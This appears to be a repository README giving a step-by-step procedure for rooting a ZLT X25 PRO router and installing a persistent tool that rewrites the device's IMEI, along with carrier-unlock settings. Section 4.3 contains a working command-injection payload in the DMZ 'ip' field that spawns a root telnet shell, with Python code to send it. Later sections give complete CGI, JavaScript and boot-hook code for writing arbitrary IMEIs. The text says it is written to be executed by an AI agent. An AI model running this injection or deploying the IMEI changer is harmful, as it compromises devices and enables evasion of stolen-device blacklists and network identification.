# ZLT X25 PRO — Persistent IMEI Tool + Router Usage tabs in Advanced Settings

> **Public release — sanitized (2026-12-17).** Device-specific IMEI values,
> serial number, host LAN/IPv6 address are redacted (`<old-imei-redacted>`,
> `<new-imei-redacted>`, `<host-lan-ip>`). The private 1 GB raw MTD dump is
> **not** in this repository; only its manifests are in `dump/`.
>
> **Safe shareable artifacts:** the 3.5.15 System Upgrade image **and** the
> one-command installer. Flash the image (optional if you are already on
> 3.5.15), get the root shell (README §4), then run `installer/install.sh`.
> It applies the config-level unlock fields + IMEI Tool + Router Usage + persistence on the
> recipient's **own** X25 PRO. Unique identity data (IMEI/serial/NV) is never
> copied: it stays the recipient's own. See “What the safe image carries —
> and what the installer adds” below.

## Repository map

| path | what |
|---|---|
| [`README.md`](README.md) | this guide: IMEI Tool, root shell, UI tab + persistence |
| [`UNLOCK_ANALYSIS.md`](UNLOCK_ANALYSIS.md) | how this unit was (apparently) unlocked |
| [`FIRMWARE_BACKUP.md`](FIRMWARE_BACKUP.md) | backup contents, validation, restore steps |
| [`REPORT.md`](REPORT.md) | chronological lab notes |
| `ui/` | final tab HTML/JS + CGI source |
| `installer/install.sh` | one-command root installer: UI + persistence + config-level unlock fields |
| `firmware/x25pro_3.5.15_sysupgrade_unlocked.tar.gz` | safe System Upgrade image (passed `sysupgrade -T`) |
| `dump/` | manifests/hashes only — **raw `.bin` is private and absent** |
| `scripts/` | dump/build helper scripts |
| `unlock_config_evidence.txt` | captured lock-related config values |
| [`REFERENCES.md`](REFERENCES.md) | community prior-art links (ZLT X28) |

### What the safe image carries — and what the installer adds

**Read this first:** `firmware/x25pro_3.5.15_sysupgrade_unlocked.tar.gz` is the
3.5.15 base system image only. The **full toolkit path** is:
flash this image (if needed) → get the root shell (README §4) → run
[`installer/install.sh`](installer/install.sh). The installer reproduces the
same modified state (unlock-related config, IMEI Tool tab, persistence,
copyright) on the recipient's **own** X25 PRO, while keeping their own
IMEI/serial/NV and calibration.

The standalone image:

- ✅ ZLT X25 PRO **3.5.15 base images for slot A** — system/modem/boot images
  the firmware's own upgrade script expects, with an ENDC-matched `vendor_info`.
- ❌ **No unlock config by itself.** The lock fields live in
  `/mnt/data/etc/tzcfg` (user_config), which System Upgrade does not touch.
  **The installer applies them** after root (config-level method from
  `UNLOCK_ANALYSIS.md`; inference, untested from a locked state).
- ❌ **No IMEI Tool tab by itself.** The tab lives in `/tzwww` + our `/data`
  persistence files. **The installer installs and persists it.**
- ❌ **No IMEI / serial / NV in the image — intentionally.** These are
  `/productinfo` + per-unit NV data; the recipient keeps their own and the
  installer never writes them.

**So:** the toolkit (image + installer) restores the same behaviour and
customisations as the reference unit, not a copy of its identity or every
personal setting.

### One-command installer

If you already have the root shell, [`installer/install.sh`](installer/install.sh)
performs all of the installation in one go (UI files, persistence, config-level
unlock fields, copyright). It never writes an IMEI:

```sh
cd /tmp
curl -sL -o install.sh https://raw.githubusercontent.com/GideonBature/zlt-x25-pro-toolkit/main/installer/install.sh
sh install.sh
```

Then clean up the DMZ/telnet and reboot. See [`installer/README.md`](installer/README.md).
The config-level unlock fields are the inferred method from `UNLOCK_ANALYSIS.md`
(not tested from a locked state); the installer was tested end-to-end on the
reference X25 PRO.

> **Status:** implemented and verified on 2026-12-17 against a live ZLT X25 PRO.
> It survives a reboot (tested).
> **This document is written to be executed by a human or an AI agent.**

---

## ⚠️ Read this first

This produces a **root-level** change to your router. It uses a command-injection
bug in the router's DMZ field to open a root telnet shell. Only do this on a
router you own / are authorised to modify, and only if changing the IMEI is
legal in your jurisdiction.

- Do **not** flash any ZLT X28 firmware to an X25 PRO. The X28 files are a
  different SoC/firmware; they will brick an X25 PRO. This guide uses **only
  the running firmware's own files and the device's own AT commands**.
- Do not leave the temporary root shell enabled. §7 includes the mandatory
  cleanup (DMZ off, injected field cleared, telnetd stopped, logout).
- The admin password used in the verified run was the default `admin` (user
  `admin`). Use your own password in place of it. Do not brute-force; repeated
  wrong logins reduce `login_times`.
- A wrong IMEI may make the device unusable on cellular networks.

---

## 1. What this guide builds

After following this README:

- **Device Settings → Advanced Settings** contains a new tab named
  **IMEI Tool**, next to Band Lock / Local Physical Cell Locking.
- The tab shows the current IMEI and lets you:
  - **Read IMEI** — reads the modem via AT command `AT+CGSN`
  - **Write IMEI** — writes a 15-digit IMEI via `AT+EGMR=1,7,"<IMEI>"`
- **Device Settings → Advanced Settings** also contains a new **Router Usage** tab,
  which reads the router's own statistical flow files and shows this month's
  **Today / This week / This month / This year** totals and a daily chart —
  without needing any Mac app to be running.
- The change is **persistent across reboot**:
  - the modem AT value,
  - `/productinfo/imei` (the boot-time IMEI source),
  - `/tmp/.devinfo_module_data` (the Device Info cache),
  - the UI itself (tab page, JS, `advancedConfig.js`, ...)

### Verified environment

| Item | Value |
|---|---|
| Router model | ZLT X25 PRO (Tozed Kangwei) |
| Gateway | `192.168.1.1` (LAN, `/24`) |
| Firmware | `3.5.15`, build `2023-12-29_02:18` |
| HW version | `TZ7.823.450A` |
| Config version | `X25PRO Unlocked` (after our edit; was `X25PRO Unlocked By Paragon®`) |
| Modem | Quectel **RG500L-EU** (`module_type`) |
| HTTP admin UI | `http://192.168.1.1/` — files under `/tzwww` |
| HTTP API | `POST http://192.168.1.1/cgi-bin/http.cgi` (JSON) |

This procedure was **not** tested on any other firmware/model.

---

## 2. How it works (read this before executing)

### 2.1 Filesystem facts that drive the design

| Path | FS / mount | Persistence |
|---|---|---|
| `/` (incl. `/tzwww`, `/etc`) | overlayfs, upper=`/tmp/root/upper` (**tmpfs**) | **LOST on reboot** |
| `/rom` | squashfs, read-only | original firmware |
| `/data` | UBIFS (`/dev/ubi1_2`) | **persistent** |
| `/productinfo` | yaffs2, `/dev/block/productinfo` | **persistent** |
| `/mnt/data` | yaffs2, `/dev/block/user_config` | **persistent** |
| `/tmp` | tmpfs | lost on reboot |

So: editing `/tzwww/...` changes the UI **only until the next reboot**. To
persist, files are stored in `/data/local/imei_ui/`.

OpenWrt's boot scripts provide the hook:

- `/etc/init.d/1restore` (START=00) does:
  ```sh
  CONFIG_FILE_TAR=/data/sysupgrade.tgz
  if [ -f $CONFIG_FILE_TAR ]; then cd /; tar -xzf $CONFIG_FILE_TAR; rm -f $CONFIG_FILE_TAR; fi
  ```
  → a tar at `/data/sysupgrade.tgz` is extracted to `/` on every boot and
  then deleted.
- `/etc/init.d/done` (START=95) runs `/etc/rc.local`.

**Persistence recipe used here**

1. Persistent copy of every file lives under
   `/data/local/imei_ui/root/tzwww/...`.
2. `/data/sysupgrade.tgz` contains `etc/rc.local` plus the changed
   `/tzwww` files. On boot, `1restore` extracts it, then deletes the tar.
3. The extracted `/etc/rc.local` contains, before `exit 0`:
   ```sh
   [ -x /data/local/imei_ui/boot.sh ] && /data/local/imei_ui/boot.sh
   ```
4. `boot.sh` re-copies the files from the persistent store to `/tzwww/`,
   chmods the CGI, and **re-arms `/data/sysupgrade.tgz`** for the following
   boot:
   ```sh
   #!/bin/sh
   cp -r /data/local/imei_ui/root/tzwww/. /tzwww/
   chmod 755 /tzwww/cgi-bin/imei_tool.cgi
   cp /data/local/imei_ui/sysupgrade.tgz /data/sysupgrade.tgz
   ```

Without the rc.local hook, the UI would survive exactly **one** boot (because
`1restore` deletes the tarball after extracting it). Without the tar, the
files would be gone after the very first reboot. Both parts are required.

### 2.2 IMEI data flow (the part people usually get wrong)

Write IMEI using **three coordinated places**:

| Location | What it is | How to read/write |
|---|---|---|
| modem | current IMEI, accessible by AT | `mipc_wan_cli --at_cmd_old 'AT+CGSN'`; write `mipc_wan_cli --at_cmd_old 'AT+EGMR=1,7,"<15-digit>"'` |
| `/productinfo/imei` | plain text, 15 digits + newline — **boot-time source of truth** | read/write the file |
| `/tmp/.devinfo_module_data` | cache read by `cmd 133` / Device Info, line `module_imei:<15 digits>` | `sed -i 's/^module_imei:.*/module_imei:<IMEI>/' /tmp/.devinfo_module_data` |

Why all three:

- `AT+EGMR` immediately changes `AT+CGSN` (our write returned OK and `AT+CGSN`
  returned the new value), but after reboot the firmware reloads the old IMEI
  from `/productinfo/imei` — so a write that only sends the AT command reverts.
- The normal Device Info page reads `cmd 133.module_imei` from
  `/tmp/.devinfo_module_data`; that cache is **not** automatically refreshed
  by `AT+EGMR`. So even without reboot the normal UI still shows the old value
  until the cache line is replaced (or until reboot).
- After updating both `/productinfo/imei` and the cache, `cmd 133` immediately
  reflects the new value and it persists through reboot.

The verified example changed `<old-imei-redacted>` → `<new-imei-redacted>` and it
survived a reboot. (Your own IMEI is different — never type another device's
IMEI.)

### 2.3 Secondary data found (not needed but useful to know)

- `/mnt/vendor/nvdata/md/NVRAM/NVD_IMEI/LD0B_001` is a binary modem NVM
  file (not plaintext; do not edit it by hand).
- `netstat -lntp` on the router: `0.0.0.0:3517 wapp` (MediaTek Wi-Fi daemon),
  `127.0.0.1:17171 atcid`, `:80/:443 mini_httpd`, `53 dnsmasq`.
  **3517 is not an IMEI interface**; 17171 is localhost-only.
- `/usr/bin/atci_service` contains factory strings `AT%IMEI`..`AT%IMEI4`
  but we did not need it; the normal path is `mipc_wan_cli --at_cmd_old ...`.

---

## 3. Prerequisites

- A computer on the same LAN as the router (verified: Wi-Fi client
  `<host-lan-ip>`).
- Router web admin credentials (`admin` on the verified device; default password
  was `admin`). `admin` has `user_level 2` (the admin/senior account).
- Tools: `curl`, `python3` (3.x), and a way to open a TCP socket to port 23
  (`telnet`/`nc`/Python). On macOS/Linux, all typical.
- Backup what you change before changing it:
  - `/productinfo/imei`
  - `/etc/rc.local`
  - `/tzwww/js/advance/advancedConfig.js`
  - `/tzwww/copyright`

The helper files used by this guide (exact contents included below) also exist
next to this README in `ui/`:

- `ui/imei_tool.cgi`
- `ui/advance_imeiTool.html`
- `ui/advance_imeiTool.js`
- `ui/live_advancedConfig.js`

Their MD5s (for verification):

| file | MD5 |
|---|---|
| `imei_tool.cgi` | `e0b8f96b8990d73afca57842fa5eb430` |
| `advance_imeiTool.html` | `25fa1a522f07f6bea5750c2e41c96776` |
| `advance_imeiTool.js` | `4cf091d5f032365db6f07ba866b8381c` |
| `advancedConfig.js` (patched) | `9eba1f4b38025492458aa6a0d0e61f48` |

---

## 4. Phase A — log in and get a root shell

### 4.1 The JSON API in one paragraph

All calls are HTTP `POST` to `http://192.168.1.1/cgi-bin/http.cgi` with
`Content-Type: application/json` and a JSON body such as
`{"cmd":<num>,"method":"GET"|"POST","sessionId":"<session>","language":"en"}`.
`method` inside JSON is app-level (GET-style reads vs POST-style writes); the
HTTP request is always POST. `sessionId` is in the body — there are no auth
cookies to rely on.

### 4.2 Login sequence (verified)

1. Challenge:
   ```json
   {"cmd":232,"method":"GET","sessionId":"","language":"en"}
   ```
   Response includes `"token":"<32 hex>"` (and `buffer`, `netx_login_time`).
2. Compute `passwd = sha256( token + password )`, lowercase hex, no separators.
3. Generate any 64 lowercase hex value as the login `sessionId` (e.g.
   `os.urandom(32).hex()`), then:
   ```json
   {"cmd":100,"method":"POST","sessionId":"<64 hex>",
    "username":"admin","passwd":"<sha256 hex>",
    "isAutoUpgrade":"0","subcmd":0,"language":"en"}
   ```
   Response on success: `success:true`, `user_level:"2"`, `AUTH:"AUTH"`,
   and **a different `sessionId`**. **Use the returned `/sessionId` for all
   further requests — not the one you sent.**
4. To POST privileged commands, first get a "POST token":
   ```json
   {"cmd":233,"method":"GET","sessionId":"<returned session>","language":"en"}
   ```
   → `{"success":true,"cmd":233,"token":"<32 hex>"}`.
   Send that string as the `token` field on subsequent POST command bodies.
   (The UI calls `resetTime()`/cmd 233 after many POST actions to refresh it.)

Python implementation you can copy into `login.py` and run:

```python
import json, os, hashlib, urllib.request

BASE = "http://192.168.1.1/cgi-bin/http.cgi"
USER = "admin"
PASSWORD = "admin"          # <-- change to your actual admin password

def api(p):
    req = urllib.request.Request(BASE, data=json.dumps(p).encode(),
                                 headers={"Content-Type": "application/json"})
    return json.loads(urllib.request.urlopen(req, timeout=20).read())

def login():
    r = api({"cmd": 232, "method": "GET", "sessionId": "", "language": "en"})
    token = r["token"]
    passwd = hashlib.sha256((token + PASSWORD).encode()).hexdigest()
    r = api({"cmd": 100, "method": "POST",
             "sessionId": os.urandom(32).hex(),
             "username": USER, "passwd": passwd,
             "isAutoUpgrade": "0", "subcmd": 0, "language": "en"})
    if not r.get("success"):
        raise SystemExit("login failed: %r" % r)
    return r["sessionId"], r.get("user_level")        # e.g. "<64 hex>", "2"

def post_token(session):
    return api({"cmd": 233, "method": "GET", "sessionId": session,
                "language": "en"})["token"]
```

Do **not** use `INIT_PAGE.account_level` (cmd 80) as an authentication check:
it is global state, not session-bound. A fake 64-hex session can still see
`account_level:"2"` after someone has logged in. `cmd 207` (Device Info) **is**
session-bound: a real session gets `success:true`, a fake one gets `NO_AUTH`
(we use this in the CGI).

Account levels on this firmware (config `/mnt/data/etc/tzcfg/main_config`):

| key | value | user_level |
|---|---|---|
| `SYS_USER_LOGIN_NAME` / `SYS_USER_LOGIN_PWD` | `root` / `admin` | 3 (least privilege, “普通用户”) |
| `SYS_SENIOR_LOGIN_NAME` / `SYS_SENIOR_LOGIN_PWD` | `admin` / `admin` | 2 (this guide's admin account) |
| `SYS_SUPER_LOGIN_NAME` | `superadmin` | 1 (super admin) |

(The names are inverted: the web account `root` is the **ordinary low-privilege
user** here. The “root” shell below comes from the injection, not from that
account. `superadmin` has no plaintext password in main_config; the serial
login script defaults it to 83583000, but the HTTP login rejected that in our
tests — do not depend on it.)

### 4.3 Root shell via the DMZ command injection (verified working on X25 PRO 3.5.15)

The DMZ API is `NETWORK_SERVICE` (cmd 172), subcmd 6. Its (client-side only)
form normally sends `enabled:"1"`, `ip:"<an IPv4 address>"`. The backend
passes the IP into a shell command — the X28 1.5.13 community found the
injection and it also works on this X25 PRO firmware.

With the admin session, get a POST token (cmd 233) and send exactly:

```json
{"enabled":"1",
 "ip":"192.168.1.1 ; telnetd -l /bin/ash",
 "cmd":172,"method":"POST","subcmd":6,"success":true,
 "language":"en","sessionId":"<session>","token":"<post token>"}
```

Expected response: `{"success":true,"cmd":172,"message":""}`.

Python:

```python
def enable_root_shell(session):
    return api({"enabled": "1",
                "ip": "192.168.1.1 ; telnetd -l /bin/ash",
                "cmd": 172, "method": "POST", "subcmd": 6,
                "success": True, "language": "en",
                "sessionId": session, "token": post_token(session)})
```

Then TCP port 23 opens. Connect from the host:

```sh
# either
telnet 192.168.1.1
# or (no nc on the router; host nc is fine):
nc 192.168.1.1 23
```

There is no login prompt; it is a BusyBox ash shell. Confirm:

```sh
id          # uid=0(root) gid=0(root)
```

> If `id` is not uid 0 root, STOP. Do not modify anything. The injection is
> not effective on your build.
>
> Note: BusyBox on the router has **no `nc` / no `base64` applet**. You can
> use host tools or Python for socket I/O. (`openssl` is available as
> `/usr/bin/openssl`.) BusyBox `grep` supports `-r` but not `-R`.

### 4.4 (Do not stop here) — after the install, you MUST close this shell

All the cleanup commands are in **§7 Cleanup**. In short:
force-disable DMZ (`enabled:"0"`), clear `TZ_DMZ_DEST_IP` via `mdlcfg -a`,
`killall telnetd`, and logout (cmd 101). Otherwise you leave both the DMZ
configuration and a root telnet listener behind.

---

## 5. Phase B — install the IMEI Tool tab

Perform these steps from the root shell (files are under `/tzwww`).

### 5.1 Files to create

1. `/tzwww/cgi-bin/imei_tool.cgi` — mode 755
2. `/tzwww/html/advance/imeiTool.html`
3. `/tzwww/js/advance/imeiTool.js`
4. Patch `/tzwww/js/advance/advancedConfig.js` to add the tab.

### 5.2 `/tzwww/cgi-bin/imei_tool.cgi`

This CGI does the work. It:

- accepts `POST` form-urlencoded params `action=read|write`,
  `sessionId=<sessionStorage.sessionId>`, and `imei=<15 digits>`
- validates sessionId format (64 lowercase hex) and then **verifies the session
  with `cmd 207`** (session-bound) — only a valid logged-in session passes
- read: `mipc_wan_cli --at_cmd_old 'AT+CGSN'`
- write: validates exactly 15 digits → `mipc_wan_cli --at_cmd_old 'AT+EGMR=1,7,"<IMEI>"'`
  → on OK, **writes `/productinfo/imei`**, updates the `module_imei:` line in
  `/tmp/.devinfo_module_data`, `sync`, then re-reads `AT+CGSN` and returns JSON.
- Uses `http://192.168.1.1/cgi-bin/http.cgi` for its session check. Do **not**
  change that to `127.0.0.1`: requests to 127.0.0.1 return HTTP 200 with an
  empty body on this firmware (host-based restriction), which silently breaks
  the check.

Create it with this content and `chmod 755`:

```sh
#!/bin/sh
# IMEI read/write CGI for ZLT X25 PRO.
# Requires a logged-in level 1 or 2 web session.
printf 'Content-Type: application/json\r\nCache-Control: no-store\r\n\r\n'

QS=""
if [ "$REQUEST_METHOD" = "POST" ]; then
  CL=${CONTENT_LENGTH:-0}
  if [ "$CL" -gt 0 ] 2>/dev/null; then
    QS=$(dd bs=1 count="$CL" 2>/dev/null)
  fi
fi
if [ -n "$QUERY_STRING" ]; then QS="$QS&$QUERY_STRING"; fi

getval() {
  printf '%s' "$QS" | tr '&' '\n' | sed -n "s/^$1=//p" | head -n 1
}

action=$(getval action)
sid=$(getval sessionId)

# sessionId must be 64 hex chars (prevents JSON injection below)
printf '%s' "$sid" | grep -qE '^[0-9a-f]{64}$' || {
  printf '{"success":false,"message":"invalid session"}'
  exit 0
}

# Validate the session through a session-bound API call (cmd 207).
# (INIT_PAGE's account_level is global and is NOT a valid session check.)
resp=$(curl -s --max-time 5 -H 'Content-Type: application/json' \
  --data "{\"cmd\":207,\"method\":\"GET\",\"sessionId\":\"$sid\",\"language\":\"en\"}" \
  http://192.168.1.1/cgi-bin/http.cgi)
printf '%s' "$resp" | grep -q '"success":true,"cmd":207' || {
  printf '{"success":false,"message":"not logged in"}'
  exit 0
}

case "$action" in
  read)
    out=$(mipc_wan_cli --at_cmd_old 'AT+CGSN' 2>&1)
    imei=$(printf '%s' "$out" | tr -d '\r' | grep -oE '[0-9]{15}' | head -n 1)
    if [ -n "$imei" ]; then
      printf '{"success":true,"imei":"%s"}' "$imei"
    else
      printf '{"success":false,"message":"AT read failed"}'
    fi
    ;;
  write)
    imei=$(getval imei)
    printf '%s' "$imei" | grep -qE '^[0-9]{15}$' || {
      printf '{"success":false,"message":"IMEI must be 15 digits"}'
      exit 0
    }
    out=$(mipc_wan_cli --at_cmd_old "AT+EGMR=1,7,\"$imei\"" 2>&1)
    if printf '%s' "$out" | grep -q 'OK'; then
      # The firmware reloads the IMEI from /productinfo/imei at boot; without
      # updating it, a reboot would restore the old IMEI.
      printf '%s\n' "$imei" > /productinfo/imei
      # Refresh the devinfo cache that cmd 133 (Device Info) reads.
      sed -i "s/^module_imei:.*/module_imei:$imei/" /tmp/.devinfo_module_data 2>/dev/null
      sync
      cur=$(mipc_wan_cli --at_cmd_old 'AT+CGSN' 2>&1 | tr -d '\r' | grep -oE '[0-9]{15}' | head -n 1)
      printf '{"success":true,"imei":"%s","message":"IMEI written and saved"}' "$cur"
    else
      printf '{"success":false,"message":"AT write failed"}'
    fi
    ;;
  *)
    printf '{"success":false,"message":"unknown action"}'
    ;;
esac
exit 0
```

```sh
chmod 755 /tzwww/cgi-bin/imei_tool.cgi
```

### 5.3 `/tzwww/html/advance/imeiTool.html`

```html
<meta http-equiv="Content-Type" content="text/html; charset=UTF-8">
<script type="text/javascript" src="../../js/advance/imeiTool.js"></script>
<div id="child_container" v-cloak>
    <div id="child_template" style="float:left;width:60%;">
        <table class="detail" cellspacing="0">
            <tr>
                <th>Current IMEI</th>
                <td>
                    <el-input v-model="currentImei" :readonly="true" name="currentImei" style="width:260px;"></el-input>
                    <div style="margin-top:8px;">
                        <el-button type="primary" @click="readImei" :disabled="busy">Read IMEI</el-button>
                    </div>
                </td>
            </tr>
            <tr>
                <th>Write IMEI</th>
                <td>
                    <el-input v-model="newImei" maxlength="15" name="newImei" placeholder="15-digit IMEI" style="width:260px;"></el-input>
                    <div style="margin-top:8px;">
                        <el-button type="primary" @click="writeImei" :disabled="busy">Write IMEI</el-button>
                    </div>
                </td>
            </tr>
            <tr>
                <th>Result</th>
                <td>
                    <el-input type="textarea" :rows="2" readonly v-model="result"></el-input>
                </td>
            </tr>
        </table>
    </div>
    <div class="helper_box" style="float:right;">
        <div id="helper" style="height:80vh;">
            <div id="helperContainer">
                <div id="helper0">
                    <div class="helper_name">IMEI Tool</div>
                    <div class="helper_desc">
                        <li>Sends AT commands directly to the RG500L-EU modem via the router's root AT interface.</li>
                    </div>
                    <div class="helper_name">Read IMEI</div>
                    <div class="helper_desc">
                        <li>Reads and displays the current IMEI stored in the modem.</li>
                    </div>
                    <div class="helper_name">Write IMEI</div>
                    <div class="helper_desc">
                        <li>Writes a new 15-digit IMEI to the modem NVM using AT+EGMR=1,7,&quot;...&quot;.</li>
                        <li style="color:#9a6700;">This change is not reversible by a reboot. Only use an IMEI that is legally permitted for this device.</li>
                    </div>
                </div>
            </div>
        </div>
    </div>
    <span style="clear:both"></span>
</div>
```

### 5.4 `/tzwww/js/advance/imeiTool.js`

```js
$(document).ready(function () {
    function callCgi(action, imei) {
        var params = new URLSearchParams();
        params.set('action', action);
        params.set('sessionId', sessionStorage.getItem('sessionId') || '');
        if (imei !== undefined) params.set('imei', imei);
        return fetch('/cgi-bin/imei_tool.cgi', {
            method: 'POST',
            headers: {'Content-Type': 'application/x-www-form-urlencoded'},
            body: params.toString()
        }).then(function (r) { return r.text(); }).then(function (t) {
            try { return JSON.parse(t); }
            catch (e) { throw new Error('Bad server response: ' + t.slice(0, 100)); }
        });
    }

    new Vue({
        el: '#child_container',
        data: {
            currentImei: '',
            newImei: '',
            result: 'Ready.',
            busy: false
        },
        methods: {
            readImei: function () {
                var self = this;
                self.busy = true;
                self.result = 'Reading…';
                callCgi('read').then(function (j) {
                    if (j.success) {
                        self.currentImei = j.imei;
                        self.result = 'Current IMEI: ' + j.imei;
                    } else {
                        self.result = 'Read failed: ' + j.message;
                    }
                    self.busy = false;
                }).catch(function (e) {
                    self.result = String(e);
                    self.busy = false;
                });
            },
            writeImei: function () {
                var self = this;
                var v = (self.newImei || '').replace(/\s/g, '');
                if (!/^[0-9]{15}$/.test(v)) {
                    self.result = 'IMEI must be exactly 15 digits.';
                    return;
                }
                if (!confirm('Write this IMEI to the modem?\n\n' + v + '\n\nThis changes the device identity and persists across reboot.')) return;
                self.busy = true;
                self.result = 'Writing IMEI…';
                callCgi('write', v).then(function (j) {
                    if (j.success) {
                        self.currentImei = j.imei || v;
                        self.newImei = '';
                        self.result = 'Success: ' + (j.message || 'IMEI written') + ' — ' + self.currentImei;
                    } else {
                        self.result = 'Write failed: ' + j.message;
                    }
                    self.busy = false;
                }).catch(function (e) {
                    self.result = String(e);
                    self.busy = false;
                });
            }
        },
        mounted: function () {
            this.readImei();
        }
    });
});
```

### 5.5 Add the tab in `/tzwww/js/advance/advancedConfig.js`

This file builds the Advanced Settings tab list. On this firmware the live file is
exactly (one line):

```js
$(document).ready(function(){var e=TAB.advance,l=[];Page.pageHideCheck(33)&&l.push({title:DOC.lbl.ddns,url:"html/advance/ddns.html"}),"2"!=Page.networkMode&&(Page.pageHideCheck(36)&&l.push({title:e.lockFreq,url:"html/advance/lockBand.html"}),Page.pageHideCheck(37)&&l.push({title:e.lockPhyCell,url:"html/advance/lockPhyCell.html"})),Page.pageHideCheck(98)&&l.push({title:DOC.lbl.ecgiLockEnable,url:"html/advance/pciLock.html"}),Page.pageHideCheck(169)&&l.push({title:TAB.advance.alg,url:"html/advance/alg.html"}),l.push({title:"IMEI Tool",url:"html/advance/imeiTool.html"}),secondMenuClick(l,"ADVANCED_CONFIG")});
```

The only change from stock is the inserted
`l.push({title:"IMEI Tool",url:"html/advance/imeiTool.html"}),` before
`secondMenuClick(...)`. Do it idempotently with:

```sh
cp /tzwww/js/advance/advancedConfig.js /tmp/advancedConfig.js.bak
sed -i 's#,secondMenuClick(l,"ADVANCED_CONFIG")#,l.push({title:"IMEI Tool",url:"html/advance/imeiTool.html"}),secondMenuClick(l,"ADVANCED_CONFIG")#' /tzwww/js/advance/advancedConfig.js
grep -q 'IMEI Tool' /tzwww/js/advance/advancedConfig.js
```

(If the file already has an `IMEI Tool` entry, don't add it twice.)

The tab appears only while logged in, because `advancedConfig.js` runs inside
the logged-in SPA (same as the other tabs).

### 5.6 Optional cosmetic changes that were requested

They are independent of the IMEI tool but were done on the same unit:

- Copyright footer comes from `/tzwww/copyright`, a tiny JSON file:
  ```sh
  printf '{"copyright":"2002-2027"}' > /tzwww/copyright
  ```
  (`DOC.copyright = "Copyright © {0} All Rights Reserved."`; the JS fallback
  years in `js/login.js`/`js/home.js` are also 2002 on this device.)
- Configuration version is the `SYS_CFG_VER` parameter:
  ```sh
  mdlcfg -g SYS_CFG_VER        # X25PRO Unlocked By Paragon® originally
  mdlcfg -a SYS_CFG_VER='X25PRO Unlocked'
  mdlcfg -c                    # save to flash (persists across reboot)
  mdlcfg -g SYS_CFG_VER        # X25PRO Unlocked
  ```
  To restore: set `SYS_CFG_VER` back to its original value and `mdlcfg -c`.

If you only want the IMEI tab, you can skip 5.6 — but include the files you do
change in the persistence step below.

---

## 6. Phase C — make it survive a reboot

Run these in the root shell. Assumes `/data` exists and is writable (verified;
`df -h` shows `/dev/ubi1_2` on `/data`) and `/tzwww` currently has your new
files.

### 6.1 Create the persistent tree

```sh
ROOT=/data/local/imei_ui/root

mkdir -p /data/local/imei_ui/root/etc
mkdir -p "$ROOT/tzwww/cgi-bin" "$ROOT/tzwww/html/advance" \
         "$ROOT/tzwww/js/advance"

cp /tzwww/cgi-bin/imei_tool.cgi        "$ROOT/tzwww/cgi-bin/"
cp /tzwww/html/advance/imeiTool.html   "$ROOT/tzwww/html/advance/"
cp /tzwww/js/advance/imeiTool.js       "$ROOT/tzwww/js/advance/"
cp /tzwww/js/advance/advancedConfig.js "$ROOT/tzwww/js/advance/"

# Only if you also applied the optional text changes:
cp /tzwww/copyright "$ROOT/tzwww/"
# Do NOT copy /tzwww/imei.html: the standalone page was removed on purpose.

chmod 755 "$ROOT/tzwww/cgi-bin/imei_tool.cgi"

# Backups (persistent) before changing rc.local / IMEI:
cp /etc/rc.local /data/local/imei_ui/rc.local.orig
cp /productinfo/imei /data/local/imei_ui/imei.orig
```

### 6.2 `boot.sh`

```sh
cat > /data/local/imei_ui/boot.sh <<'EOF'
#!/bin/sh
cp -r /data/local/imei_ui/root/tzwww/. /tzwww/
chmod 755 /tzwww/cgi-bin/imei_tool.cgi
cp /data/local/imei_ui/sysupgrade.tgz /data/sysupgrade.tgz
EOF
chmod 755 /data/local/imei_ui/boot.sh
```

### 6.3 `rc.local` with the boot hook

Insert one line before the first `exit 0`:

```sh
mkdir -p "$ROOT/etc"
awk 'BEGIN{done=0} /^[[:space:]]*exit 0/ && !done {print "[ -x /data/local/imei_ui/boot.sh ] && /data/local/imei_ui/boot.sh"; done=1} {print}' /etc/rc.local > "$ROOT/etc/rc.local"
grep -n imei_ui "$ROOT/etc/rc.local"
```

Expected output: one line near the end, e.g. line 25:
`[ -x /data/local/imei_ui/boot.sh ] && /data/local/imei_ui/boot.sh`

### 6.4 Build `/data/sysupgrade.tgz` and arm it

The tarball MUST contain `etc/rc.local` **and** the changed `/tzwww` files.
Paths are relative to `/` (we tar from the persistent root dir).

```sh
cd "$ROOT" || exit 1
tar -czf /data/local/imei_ui/sysupgrade.tgz \
  etc/rc.local \
  tzwww/cgi-bin/imei_tool.cgi \
  tzwww/html/advance/imeiTool.html \
  tzwww/js/advance/imeiTool.js \
  tzwww/js/advance/advancedConfig.js \
  tzwww/copyright

# arm the boot restore
cp /data/local/imei_ui/sysupgrade.tgz /data/sysupgrade.tgz
tar -tzf /data/sysupgrade.tgz
```

`tar -tzf` should list exactly 6 entries (if you skip copyright, 5). Do not
include a `/tzwww/imei.html` entry.

Note: the actual device where this was developed currently has 10 tar entries:
in addition to the 6 above it also contains unchanged copies of
`tzwww/html/home.html`, `tzwww/js/login.js`, `tzwww/js/home.js`,
`tzwww/mobile_web/html/index.html` (left over from earlier edits that were later
reverted). Those extras are harmless — the required six are the ones listed.

### 6.5 How it boots afterwards — for verification/debugging

1. `0mount_all` mounts `/data` and `/productinfo`.
2. `/etc/init.d/1restore` extracts `/data/sysupgrade.tgz` to `/` and deletes it.
3. `/etc/init.d/done` runs `/etc/rc.local` → our line runs `boot.sh`.
4. `boot.sh` copies `/data/local/imei_ui/root/tzwww/.` → `/tzwww/`,
   chmods the CGI, copies the tarball back to `/data/sysupgrade.tgz`.
5. Next boot: repeat.

If you omit either the `etc/rc.local` member or the re-arm `cp` in `boot.sh`,
you get exactly one boot of persistence and the change then disappears.

---

> **Compatibility warning — System Upgrade:** the stock `/sbin/sysupgrade` saves its
> config backup to `/data/sysupgrade.tgz` (BACKUP_FILE=sysupgrade.tgz). That is the
> same file this procedure uses for its boot-armed UI archive. A real system
> upgrade will overwrite it, so after an upgrade re-run Phase C or install the
> IMEI Tool after upgrading. `sysupgrade -T` (validate only) does not write and
> is safe. See `FIRMWARE_BACKUP.md` §4.

---

## 7. Cleanup — mandatory

Do not leave the root shell/DMZ injection behind. Do this after install and
before the reboot check.

From the root shell:

```sh
mdlcfg -a TZ_DMZ_DEST_IP=          # clear the injected string
mdlcfg -e | grep -i DMZ            # TZ_DMZ_DEST_IP should be "", TZ_ENABLE_DMZ currently yes
```

Then from the host with your logged-in session, get a fresh POST token
(cmd 233) and send:

```json
{"enabled":"0","ip":"","cmd":172,"method":"POST","subcmd":6,"success":true,
 "language":"en","sessionId":"<session>","token":"<token>"}
```

Then in the root shell:

```sh
killall telnetd
```

Then from host, logout:

```json
{"cmd":101,"method":"POST","sessionId":"<session>","token":"<token>","language":"en"}
```

Final checks (from host): `nc -vz 192.168.1.1 23` must fail (connection
